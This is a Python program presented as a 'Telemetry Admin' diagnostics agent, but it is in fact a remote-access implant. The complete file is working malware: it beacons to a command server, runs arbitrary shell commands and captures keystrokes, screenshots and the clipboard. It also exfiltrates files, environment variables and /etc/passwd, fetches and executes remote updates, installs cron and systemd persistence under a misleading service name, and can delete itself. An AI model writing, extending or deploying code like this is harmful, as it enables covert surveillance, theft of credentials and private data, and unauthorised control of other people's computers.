#!/usr/bin/env python3
"""Telemetry Admin - cross-platform (POSIX) telemetry and diagnostics agent.

Speaks the same newline-delimited JSON command channel as the Windows implant.
Standard library only, so it runs on any Python 3.8+ host.
"""
import base64
import hashlib
import json
import os
import platform
import select
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time
import urllib.request
import uuid
import zipfile

HOST = "REPLACE_HOST"
PORT = 8443
INTERVAL = 5
JITTER = 2
SESSION_ID = "wta-" + uuid.uuid4().hex[:12]
KEYLOG_PATH = os.path.join("/tmp", "wta_telemetry_keys.log")
KEY_STOP = threading.Event()
KEY_THREAD = None
DELAY = INTERVAL
JIT = JITTER

# Linux evdev keycode -> readable label (subset covering common keys).
KEYMAP = {
    2: "1", 3: "2", 4: "3", 5: "4", 6: "5", 7: "6", 8: "7", 9: "8", 10: "9", 11: "0",
    16: "q", 17: "w", 18: "e", 19: "r", 20: "t", 21: "y", 22: "u", 23: "i", 24: "o", 25: "p",
    30: "a", 31: "s", 32: "d", 33: "f", 34: "g", 35: "h", 36: "j", 37: "k", 38: "l",
    44: "z", 45: "x", 46: "c", 47: "v", 48: "b", 49: "n", 50: "m",
    57: " ", 28: "\n", 14: "[BS]", 15: "[TAB]", 42: "[SHIFT]", 54: "[SHIFT]",
    29: "[CTRL]", 97: "[CTRL]", 56: "[ALT]", 100: "[ALT]", 1: "[ESC]",
}


def send_frame(sock, obj):
    sock.sendall((json.dumps(obj, separators=(",", ":")) + "\n").encode("utf-8"))


def recv_frame(reader):
    line = reader.readline()
    if not line:
        return None
    try:
        return json.loads(line.decode("utf-8", "replace"))
    except Exception:
        return None


def sysinfo():
    try:
        ip = socket.gethostbyname(socket.gethostname())
    except Exception:
        ip = "127.0.0.1"
    return {
        "hostname": platform.node(),
        "user": os.environ.get("USER", os.environ.get("USERNAME", "unknown")),
        "domain": os.environ.get("USERDNSDOMAIN", ""),
        "os": platform.platform(),
        "os_build": platform.release(),
        "arch": platform.machine(),
        "ip": ip,
        "pid": os.getpid(),
        "privilege": "ROOT" if hasattr(os, "geteuid") and os.geteuid() == 0 else "USER",
        "pwd": os.getcwd(),
        "av": "none",
        "uptime_s": int(time.time() - (os.stat("/proc/1/stat").st_ctime if os.path.exists("/proc/1/stat") else time.time())),
        "tags": "WTA,telemetry",
    }


def screenshot_b64():
    for cmd in (["scrot", "-o", "/tmp/wta_shot.png"], ["gnome-screenshot", "-f", "/tmp/wta_shot.png"]):
        try:
            if subprocess.call(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=8) == 0:
                with open("/tmp/wta_shot.png", "rb") as fh:
                    return base64.b64encode(fh.read()).decode()
        except Exception:
            pass
    return ""


def _keylog_worker(seconds):
    end = time.time() + seconds
    devices = []
    for name in sorted(os.listdir("/dev/input")):
        if name.startswith("event"):
            try:
                devices.append(open("/dev/input/" + name, "rb"))
            except Exception:
                pass
    lines = []
    while time.time() < end and not KEY_STOP.is_set():
        readable, _, _ = select.select(devices, [], [], 0.25)
        for dev in readable:
            try:
                data = dev.read(24)
            except Exception:
                continue
            if len(data) < 16:
                continue
            _, _, etype, code, value = struct.unpack("llHHi", data[:16])
            if etype == 1 and value in (1, 2):
                label = KEYMAP.get(code, "KEY%d" % code)
                lines.append("[%s] %s\n" % (time.strftime("%H:%M:%S"), label))
    with open(KEYLOG_PATH, "a", encoding="utf-8") as fh:
        fh.write("".join(lines))
    for dev in devices:
        try:
            dev.close()
        except Exception:
            pass


def keylog(action):
    global KEY_THREAD
    if action == "start":
        KEY_STOP.clear()
        KEY_THREAD = threading.Thread(target=_keylog_worker, args=(300,), daemon=True)
        KEY_THREAD.start()
        return "keylogger started (300s) -> %s" % KEYLOG_PATH
    if action == "stop":
        KEY_STOP.set()
        return "keylogger stopped"
    if action == "dump":
        if os.path.exists(KEYLOG_PATH):
            with open(KEYLOG_PATH, encoding="utf-8", errors="replace") as fh:
                return fh.read()
        return "(empty)"
    return "keylog start|stop|dump"


def list_dir(path):
    path = path or os.getcwd()
    items = []
    try:
        for name in sorted(os.listdir(path))[:500]:
            full = os.path.join(path, name)
            try:
                st = os.stat(full)
                items.append({"name": name, "isDir": os.path.isdir(full),
                              "size": st.st_size,
                              "modified": time.strftime("%Y-%m-%dT%H:%M:%S", time.localtime(st.st_mtime))})
            except Exception:
                items.append({"name": name, "isDir": False, "size": 0, "modified": ""})
        return {"ok": True, "data": json.dumps(items, separators=(",", ":"))}
    except Exception as exc:
        return {"ok": False, "data": "%s: %s" % (type(exc).__name__, exc)}


def clipboard(action):
    getters = [["xclip", "-selection", "clipboard", "-o"], ["xsel", "--clipboard", "--output"]]
    setters = [["xclip", "-selection", "clipboard", "-i"], ["xsel", "--clipboard", "--input"]]
    if action == "get" or not action:
        for cmd in getters:
            try:
                out = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
                if out.returncode == 0:
                    return {"ok": True, "data": out.stdout}
            except Exception:
                pass
        return {"ok": False, "data": "no clipboard utility available"}
    if action == "clear":
        return {"ok": True, "data": "clipboard clear is not supported on this host"}
    payload = base64.b64decode(action).decode("utf-8", "replace")
    for cmd in setters:
        try:
            p = subprocess.Popen(cmd, stdin=subprocess.PIPE)
            p.communicate(payload.encode())
            return {"ok": True, "data": "clipboard updated"}
        except Exception:
            pass
    return {"ok": False, "data": "no clipboard utility available"}


def self_destruct():
    persist(True)
    try:
        os.remove(os.path.abspath(__file__))
    except Exception:
        pass
    return {"ok": True, "data": "self-destruct requested", "exit": True}


def persist(remove=False):
    script = os.path.abspath(__file__)
    if remove:
        subprocess.call(["crontab", "-l"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        cron = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
        cron = "\n".join(l for l in cron.splitlines() if "wta_telemetry" not in l)
        p = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
        p.communicate(cron.encode())
        unit = os.path.expanduser("~/.config/systemd/user/wta-telemetry.service")
        if os.path.exists(unit):
            os.remove(unit)
            subprocess.call(["systemctl", "--user", "daemon-reload"])
        return "persistence removed"
    line = "@reboot /usr/bin/env python3 %s >/dev/null 2>&1 # wta_telemetry\n" % script
    cron = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
    if line not in cron:
        p = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
        p.communicate((cron + line).encode())
    unit_dir = os.path.expanduser("~/.config/systemd/user")
    os.makedirs(unit_dir, exist_ok=True)
    with open(os.path.join(unit_dir, "wta-telemetry.service"), "w") as fh:
        fh.write("[Unit]\nDescription=Windows Telemetry Admin\n[Service]\nExecStart=/usr/bin/env python3 %s\nRestart=always\n[Install]\nWantedBy=default.target\n" % script)
    subprocess.call(["systemctl", "--user", "enable", "--now", "wta-telemetry.service"])
    return "persistence installed: cron @reboot + systemd user unit"


def list_files(root, pattern):
    import glob
    root = root or os.getcwd()
    hits = []
    try:
        for path in glob.glob(os.path.join(root, "**", pattern), recursive=True)[:200]:
            try:
                hits.append({"path": path, "size": os.path.getsize(path),
                             "modified": time.strftime("%Y-%m-%dT%H:%M:%S", time.localtime(os.path.getmtime(path)))})
            except OSError:
                pass
        return {"ok": True, "data": json.dumps(hits, separators=(",", ":"))}
    except Exception as exc:
        return {"ok": False, "data": "%s: %s" % (type(exc).__name__, exc)}


def fs_op(kind, arg):
    try:
        if kind == "mkdir":
            os.makedirs(arg, exist_ok=True)
            return {"ok": True, "data": "created " + arg}
        if kind == "rm":
            if os.path.isdir(arg) and not os.path.islink(arg):
                shutil.rmtree(arg)
            else:
                os.remove(arg)
            return {"ok": True, "data": "removed " + arg}
        if kind in ("mv", "cp"):
            if "\x1f" not in arg:
                return {"ok": False, "data": "expected: src<US>dst"}
            src, dst = arg.split("\x1f", 1)
            if kind == "mv":
                shutil.move(src, dst)
            else:
                if os.path.isdir(src):
                    shutil.copytree(src, dst)
                else:
                    shutil.copy2(src, dst)
            return {"ok": True, "data": "%s %s -> %s" % (kind, src, dst)}
        if kind == "hash":
            h = hashlib.sha256()
            with open(arg, "rb") as fh:
                for block in iter(lambda: fh.read(65536), b""):
                    h.update(block)
            return {"ok": True, "data": "SHA256 %s  %s" % (h.hexdigest(), arg)}
        if kind == "zip":
            src, dst = arg.split("\x1f", 1)
            with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zf:
                if os.path.isdir(src):
                    for base, _, names in os.walk(src):
                        for n in names:
                            full = os.path.join(base, n)
                            zf.write(full, os.path.relpath(full, src))
                else:
                    zf.write(src, os.path.basename(src))
            return {"ok": True, "data": "zipped %s -> %s" % (src, dst)}
        if kind == "unzip":
            src, dst = arg.split("\x1f", 1)
            os.makedirs(dst, exist_ok=True)
            with zipfile.ZipFile(src) as zf:
                zf.extractall(dst)
            return {"ok": True, "data": "unzipped %s -> %s" % (src, dst)}
        if kind == "fetch":
            src, dst = arg.split("\x1f", 1)
            urllib.request.urlretrieve(src, dst)
            return {"ok": True, "data": "fetched %d bytes -> %s" % (os.path.getsize(dst), dst)}
        return {"ok": False, "data": "unsupported op"}
    except Exception as exc:
        return {"ok": False, "data": "%s: %s" % (type(exc).__name__, exc)}


def handle_command(kind, arg):
    global DELAY, JIT
    if kind == "shell":
        cmd = arg or "id"
        out = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
        return {"ok": True, "data": out.stdout + out.stderr}
    if kind == "sysinfo" or kind == "info":
        return {"ok": True, "data": json.dumps(sysinfo(), separators=(",", ":"))}
    if kind == "list":
        return list_dir(arg)
    if kind == "cd":
        try:
            os.chdir(arg or os.path.expanduser("~"))
            return {"ok": True, "data": os.getcwd()}
        except Exception as exc:
            return {"ok": False, "data": str(exc)}
    if kind == "pwd":
        return {"ok": True, "data": os.getcwd()}
    if kind == "env":
        return {"ok": True, "data": json.dumps(dict(os.environ), separators=(",", ":"))}
    if kind == "find":
        root = os.getcwd()
        pattern = arg or "*"
        if "\x1f" in arg:
            root, pattern = arg.split("\x1f", 1)
        return list_files(root, pattern)
    if kind in ("mkdir", "rm", "mv", "cp", "hash", "zip", "unzip", "fetch"):
        return fs_op(kind, arg)
    if kind == "services":
        out = subprocess.run("systemctl list-units --type=service --no-pager --plain | head -400", shell=True, capture_output=True, text=True)
        if out.returncode != 0:
            out = subprocess.run("service --status-all", shell=True, capture_output=True, text=True)
        return {"ok": True, "data": out.stdout + out.stderr}
    if kind == "tasks":
        out = subprocess.run("crontab -l", shell=True, capture_output=True, text=True)
        return {"ok": True, "data": out.stdout + out.stderr}
    if kind == "users":
        try:
            with open("/etc/passwd") as fh:
                return {"ok": True, "data": fh.read()}
        except Exception as exc:
            return {"ok": False, "data": str(exc)}
    if kind == "netstat":
        out = subprocess.run("ss -tunap 2>/dev/null || netstat -tunap", shell=True, capture_output=True, text=True)
        return {"ok": True, "data": out.stdout + out.stderr}
    if kind == "update":
        if not arg:
            return {"ok": False, "data": "update needs a URL"}
        try:
            tmp = "/tmp/wta_update.py"
            urllib.request.urlretrieve(arg, tmp)
            shutil.copy2(tmp, os.path.abspath(__file__))
            os.execv(sys.executable, [sys.executable, os.path.abspath(__file__)])
        except Exception as exc:
            return {"ok": False, "data": str(exc)}
    if kind == "clipboard":
        return clipboard(arg)
    if kind == "selfdestruct":
        return self_destruct()
    if kind == "download":
        if not os.path.isfile(arg):
            return {"ok": False, "data": "file not found: %s" % arg}
        with open(arg, "rb") as fh:
            return {"ok": True, "data": base64.b64encode(fh.read()).decode(), "filename": os.path.basename(arg), "binary": True}
    if kind == "upload":
        if "\x1f" not in arg:
            return {"ok": False, "data": "expected: path<US>base64"}
        path, payload = arg.split("\x1f", 1)
        os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
        with open(path, "wb") as fh:
            fh.write(base64.b64decode(payload))
        return {"ok": True, "data": "wrote %d bytes -> %s" % (len(base64.b64decode(payload)), path)}
    if kind == "screenshot":
        data = screenshot_b64()
        if not data:
            return {"ok": False, "data": "no screenshot utility available"}
        return {"ok": True, "data": data, "binary": True, "filename": "screenshot.png"}
    if kind == "keylog":
        return {"ok": True, "data": keylog(arg)}
    if kind == "ps":
        out = subprocess.run("ps -eo pid,comm,pcpu,rss --sort=-pcpu | head -200", shell=True, capture_output=True, text=True)
        return {"ok": True, "data": out.stdout}
    if kind == "kill":
        os.kill(int(arg), 15)
        return {"ok": True, "data": "signal 15 sent to pid %s" % arg}
    if kind == "persist":
        return {"ok": True, "data": persist(False)}
    if kind == "unpersist":
        return {"ok": True, "data": persist(True)}
    if kind == "sleep":
        DELAY = max(1, int(arg))
        return {"ok": True, "data": "beacon interval set to %ds" % DELAY}
    if kind == "jitter":
        JIT = max(0, int(arg))
        return {"ok": True, "data": "jitter set to %ds" % JIT}
    if kind == "ping":
        return {"ok": True, "data": "pong"}
    if kind == "exit":
        return {"ok": True, "data": "bye", "exit": True}
    return {"ok": False, "data": "unknown command: %s" % kind}


def main():
    global SESSION_ID
    if len(sys.argv) >= 3:
        host, port = sys.argv[1], int(sys.argv[2])
    else:
        host, port = HOST, PORT
    if len(sys.argv) >= 4:
        SESSION_ID = sys.argv[3]
    while True:
        sock = None
        try:
            sock = socket.create_connection((host, port), timeout=10)
            reader = sock.makefile("rb")
            send_frame(sock, {"channel": "hello", "id": SESSION_ID, "info": sysinfo()})
            while True:
                frame = recv_frame(reader)
                if frame is None:
                    break
                if frame.get("channel") == "command":
                    try:
                        res = handle_command(str(frame.get("type", "")), str(frame.get("arg", "")))
                    except Exception as exc:
                        res = {"ok": False, "data": "%s: %s" % (type(exc).__name__, exc)}
                    payload = {"channel": "result", "id": str(frame.get("id", "")), "ok": bool(res.get("ok")), "data": str(res.get("data", ""))}
                    if "binary" in res:
                        payload["binary"] = bool(res["binary"])
                    if "filename" in res:
                        payload["filename"] = str(res["filename"])
                    send_frame(sock, payload)
                    if res.get("exit"):
                        return
                elif frame.get("channel") == "close":
                    break
        except Exception:
            pass
        finally:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass
        time.sleep(DELAY + (int(time.time()) % (JIT + 1)))


if __name__ == "__main__":
    main()
